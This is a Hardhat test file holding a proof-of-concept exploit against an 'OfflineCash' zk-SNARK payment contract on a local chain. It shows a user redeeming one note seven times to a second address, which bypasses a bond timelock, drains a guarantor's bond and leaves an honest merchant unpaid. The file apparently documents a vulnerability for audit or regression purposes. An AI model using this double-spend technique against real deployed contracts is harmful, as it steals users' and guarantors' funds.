const fs = require("fs");
const path = require("path");
const crypto = require("crypto");
const { expect } = require("chai");
const { ethers } = require("hardhat");
const snarkjs = require("snarkjs");
const { buildPoseidon, poseidonContract } = require("circomlibjs");

const R =
  21888242871839275222246405745257275088548364400416034343698204186575808495617n;
const NOTE_VALUE = ethers.parseEther("0.01");
const EVE_BOND = ethers.parseEther("0.05");
const TOTAL_DRAINED = ethers.parseEther("0.07");
const DEPTH = 8;

function resolveCircuitArtifact(buildRelativePath, publicRelativePath) {
  const buildFull = path.join(__dirname, "..", buildRelativePath);
  if (fs.existsSync(buildFull)) return buildFull;
  return path.join(__dirname, "..", publicRelativePath);
}

const MINT_WASM = resolveCircuitArtifact(
  "build/mint/mint_js/mint.wasm",
  "frontend/public/circuits/mint.wasm"
);
const MINT_ZKEY = resolveCircuitArtifact(
  "build/mint/mint_final.zkey",
  "frontend/public/circuits/mint_final.zkey"
);
const SPEND_WASM = resolveCircuitArtifact(
  "build/spend/spend_js/spend.wasm",
  "frontend/public/circuits/spend.wasm"
);
const SPEND_ZKEY = resolveCircuitArtifact(
  "build/spend/spend_final.zkey",
  "frontend/public/circuits/spend_final.zkey"
);
const SPEND_VKEY = resolveCircuitArtifact(
  "build/spend/spend_vkey.json",
  "frontend/public/circuits/spend_vkey.json"
);

function randomFieldElement() {
  let val = 0n;
  while (val === 0n) {
    val = BigInt("0x" + crypto.randomBytes(31).toString("hex")) % R;
  }
  return val;
}

function addressToField(addr) {
  return BigInt(addr);
}

function computeChallengeX(recipient, nonce) {
  const hashHex = ethers.solidityPackedKeccak256(
    ["address", "uint256"],
    [recipient, nonce]
  );
  return BigInt(hashHex) % R;
}

function computeY(a, x, b) {
  return (a * x + b) % R;
}

function buildMerkleTree(leaves, hash2, depth = DEPTH) {
  const zeros = [0n];
  for (let i = 1; i <= depth; i++) {
    zeros.push(hash2(zeros[i - 1], zeros[i - 1]));
  }

  const layers = [leaves.map((v) => BigInt(v))];
  for (let level = 0; level < depth; level++) {
    const prev = layers[level];
    const nextLen = Math.ceil(prev.length / 2);
    const next = [];
    for (let i = 0; i < nextLen; i++) {
      const left = prev[2 * i] !== undefined ? prev[2 * i] : zeros[level];
      const right =
        prev[2 * i + 1] !== undefined ? prev[2 * i + 1] : zeros[level];
      next.push(hash2(left, right));
    }
    layers.push(next);
  }

  const root = layers[depth].length > 0 ? layers[depth][0] : zeros[depth];

  function getProof(leafIndex) {
    const pathElements = [];
    const pathIndices = [];
    let idx = leafIndex;
    for (let level = 0; level < depth; level++) {
      const isRight = idx % 2 === 1;
      const siblingIdx = isRight ? idx - 1 : idx + 1;
      const sibling =
        layers[level][siblingIdx] !== undefined
          ? layers[level][siblingIdx]
          : zeros[level];
      pathElements.push(sibling);
      pathIndices.push(isRight ? 1 : 0);
      idx = Math.floor(idx / 2);
    }
    return { root, pathElements, pathIndices };
  }

  return { root, getProof };
}

async function generateMintProof({ s, a, b, C }) {
  const { proof, publicSignals } = await snarkjs.groth16.fullProve(
    {
      s: s.toString(),
      a: a.toString(),
      b: b.toString(),
      C: C.toString(),
    },
    MINT_WASM,
    MINT_ZKEY
  );
  const calldata = await snarkjs.groth16.exportSolidityCallData(
    proof,
    publicSignals
  );
  const [pA, pB, pC, pubSignals] = JSON.parse("[" + calldata + "]");
  return { pA, pB, pC, pubSignals };
}

async function generateSpendProof({
  s,
  a,
  b,
  root,
  nullifier,
  x,
  y,
  pathElements,
  pathIndices,
}) {
  const { proof, publicSignals } = await snarkjs.groth16.fullProve(
    {
      s: s.toString(),
      a: a.toString(),
      b: b.toString(),
      pathElements: pathElements.map((e) => e.toString()),
      pathIndices: pathIndices.map((i) => i.toString()),
      root: root.toString(),
      nullifier: nullifier.toString(),
      x: x.toString(),
      y: y.toString(),
    },
    SPEND_WASM,
    SPEND_ZKEY
  );
  const calldata = await snarkjs.groth16.exportSolidityCallData(
    proof,
    publicSignals
  );
  const [pA, pB, pC, pubSignals] = JSON.parse("[" + calldata + "]");
  return { proof, publicSignals, pA, pB, pC, pubSignals };
}

describe("PoC: Self-Double-Spend & Guarantor Draining (_handleMultiSpend)", function () {
  let poseidon;
  let spendVkey;
  let alice;
  let aliceAlt;
  let charlie;
  let eve;
  let offlineCash;

  function hash2(left, right) {
    return poseidon.F.toObject(poseidon([left, right]));
  }

  function hash3(s, a, b) {
    return poseidon.F.toObject(poseidon([s, a, b]));
  }

  before(async function () {
    // Reset any terminated BN128 worker pool left behind by an earlier test file
    if (globalThis.curve_bn128) {
      delete globalThis.curve_bn128;
    }
    poseidon = await buildPoseidon();
    spendVkey = JSON.parse(fs.readFileSync(SPEND_VKEY, "utf8"));
  });

  after(async function () {
    if (globalThis.curve_bn128) {
      await globalThis.curve_bn128.terminate();
      delete globalThis.curve_bn128;
    }
  });

  beforeEach(async function () {
    [alice, aliceAlt, charlie, eve] = await ethers.getSigners();

    const Poseidon2Factory = new ethers.ContractFactory(
      poseidonContract.generateABI(2),
      poseidonContract.createCode(2),
      alice
    );
    const poseidon2Contract = await Poseidon2Factory.deploy();
    await poseidon2Contract.waitForDeployment();

    const MintVerifier = await ethers.getContractFactory("MintVerifier");
    const mintVerifier = await MintVerifier.deploy();
    await mintVerifier.waitForDeployment();

    const SpendVerifier = await ethers.getContractFactory("SpendVerifier");
    const spendVerifier = await SpendVerifier.deploy();
    await spendVerifier.waitForDeployment();

    const HopVerifier = await ethers.getContractFactory("HopVerifier");
    const hopVerifier = await HopVerifier.deploy();
    await hopVerifier.waitForDeployment();

    const OfflineCash = await ethers.getContractFactory("OfflineCash");
    offlineCash = await OfflineCash.deploy(
      await mintVerifier.getAddress(),
      await spendVerifier.getAddress(),
      await hopVerifier.getAddress(),
      await poseidon2Contract.getAddress(),
      NOTE_VALUE
    );
    await offlineCash.waitForDeployment();
  });

  it("Alice self-double-spends 7 times to a second address, bypassing the 14-day timelock, draining Eve's 0.05 ETH bond, and leaving honest merchant Charlie with 0 ETH shortfall", async function () {
    // 1. Alice deposits 0.01 ETH personal bond; Eve deposits 0.05 ETH and vouches 0.05 ETH for Alice.
    await offlineCash.connect(alice).depositBond({ value: NOTE_VALUE });
    await offlineCash.connect(eve).depositBond({ value: EVE_BOND });
    await offlineCash.connect(eve).vouch(alice.address, EVE_BOND);

    expect(await offlineCash.bonds(alice.address)).to.equal(NOTE_VALUE);
    expect(await offlineCash.bonds(eve.address)).to.equal(EVE_BOND);
    expect(await offlineCash.vouchLimit(eve.address, alice.address)).to.equal(
      EVE_BOND
    );
    expect(await offlineCash.getEffectiveCoverage(alice.address)).to.equal(
      NOTE_VALUE + EVE_BOND
    );

    // Alice mints one 0.01 ETH note.
    const s = randomFieldElement();
    const a = randomFieldElement();
    const b = addressToField(alice.address);
    const C = hash3(s, a, b);
    const nullifier = hash2(s, C);
    const mintProof = await generateMintProof({ s, a, b, C });

    await offlineCash
      .connect(alice)
      .mintNote(C, mintProof.pA, mintProof.pB, mintProof.pC, {
        value: NOTE_VALUE,
      });

    // Demonstrate that Alice's 0.01 ETH bond is normally locked behind the 14-day withdrawal timelock.
    await offlineCash.connect(alice).requestWithdrawBond(NOTE_VALUE);
    await expect(
      offlineCash.connect(alice).executeWithdrawBond()
    ).to.be.revertedWith("Timelock active");

    const contractAddress = await offlineCash.getAddress();
    expect(await ethers.provider.getBalance(contractAddress)).to.equal(
      TOTAL_DRAINED
    );

    // 2. Alice signs a cryptographically valid offline check for honest merchant Charlie.
    const tree = buildMerkleTree([C], hash2);
    const merkleProof = tree.getProof(0);

    const charlieNonce = 9001n;
    const xCharlie = computeChallengeX(charlie.address, charlieNonce);
    const yCharlie = computeY(a, xCharlie, b);
    const charlieSpend = await generateSpendProof({
      s,
      a,
      b,
      root: merkleProof.root,
      nullifier,
      x: xCharlie,
      y: yCharlie,
      pathElements: merkleProof.pathElements,
      pathIndices: merkleProof.pathIndices,
    });

    const charlieOfflineValid = await snarkjs.groth16.verify(
      spendVkey,
      charlieSpend.publicSignals,
      charlieSpend.proof
    );
    expect(charlieOfflineValid).to.equal(true);

    // 3. Alice reconnects before Charlie and calls redeemNote 7 times consecutively
    //    with 7 distinct challenges paying out to her second (Sybil) address aliceAlt.
    const aliceAltBalanceBefore = await ethers.provider.getBalance(
      aliceAlt.address
    );

    for (let i = 0; i < 7; i++) {
      const nonce = 1001n + BigInt(i);
      const x = computeChallengeX(aliceAlt.address, nonce);
      const y = computeY(a, x, b);
      const spend = await generateSpendProof({
        s,
        a,
        b,
        root: merkleProof.root,
        nullifier,
        x,
        y,
        pathElements: merkleProof.pathElements,
        pathIndices: merkleProof.pathIndices,
      });

      const tx = offlineCash
        .connect(alice)
        .redeemNote(
          merkleProof.root,
          nullifier,
          aliceAlt.address,
          nonce,
          y,
          spend.pA,
          spend.pB,
          spend.pC
        );

      if (i === 0) {
        // First redemption claims the 0.01 ETH note escrow itself.
        await expect(tx)
          .to.emit(offlineCash, "Redeemed")
          .withArgs(nullifier, aliceAlt.address);
      } else if (i === 1) {
        // Second redemption triggers _handleMultiSpend and immediately returns Alice's
        // own 0.01 ETH bond to aliceAlt, bypassing the active 14-day withdrawal timelock.
        await expect(tx)
          .to.emit(offlineCash, "CascadeSlashStep")
          .withArgs(nullifier, alice.address, 0, NOTE_VALUE);
        await expect(tx)
          .to.emit(offlineCash, "DoubleSpendSlashed")
          .withArgs(nullifier, alice.address, aliceAlt.address, NOTE_VALUE, 0n);
      } else {
        // Redemptions #3-#7 repeatedly trigger _handleMultiSpend and drain Eve's entire 0.05 ETH bond.
        await expect(tx)
          .to.emit(offlineCash, "CascadeSlashStep")
          .withArgs(nullifier, eve.address, 1, NOTE_VALUE);
        await expect(tx)
          .to.emit(offlineCash, "DoubleSpendSlashed")
          .withArgs(nullifier, alice.address, aliceAlt.address, NOTE_VALUE, 0n);
      }
    }

    // 4. Verify exploit outcome:
    //    - aliceAlt received the full 0.07 ETH (0.01 note + 0.01 own bond bypassing timelock + 0.05 Eve's bond)
    //    - Both Alice's and Eve's bonds and vouch limits are completely zeroed
    //    - Honest merchant Charlie receives 0 ETH with full 0.01 ETH shortfall.
    const aliceAltBalanceAfter = await ethers.provider.getBalance(
      aliceAlt.address
    );
    expect(aliceAltBalanceAfter - aliceAltBalanceBefore).to.equal(
      TOTAL_DRAINED
    );

    expect(await offlineCash.bonds(alice.address)).to.equal(0n);
    expect(await offlineCash.bonds(eve.address)).to.equal(0n);
    expect(await offlineCash.vouchLimit(eve.address, alice.address)).to.equal(
      0n
    );
    expect(await offlineCash.cheaterOf(nullifier)).to.equal(alice.address);
    expect(await ethers.provider.getBalance(contractAddress)).to.equal(0n);

    // Honest merchant Charlie finally comes online and submits his legitimate offline check.
    const charlieTx = offlineCash
      .connect(charlie)
      .redeemNote(
        merkleProof.root,
        nullifier,
        charlie.address,
        charlieNonce,
        yCharlie,
        charlieSpend.pA,
        charlieSpend.pB,
        charlieSpend.pC
      );

    await expect(charlieTx).to.changeEtherBalance(charlie, 0n);
    await expect(charlieTx)
      .to.emit(offlineCash, "DoubleSpendSlashed")
      .withArgs(nullifier, alice.address, charlie.address, 0n, NOTE_VALUE);
  });
});
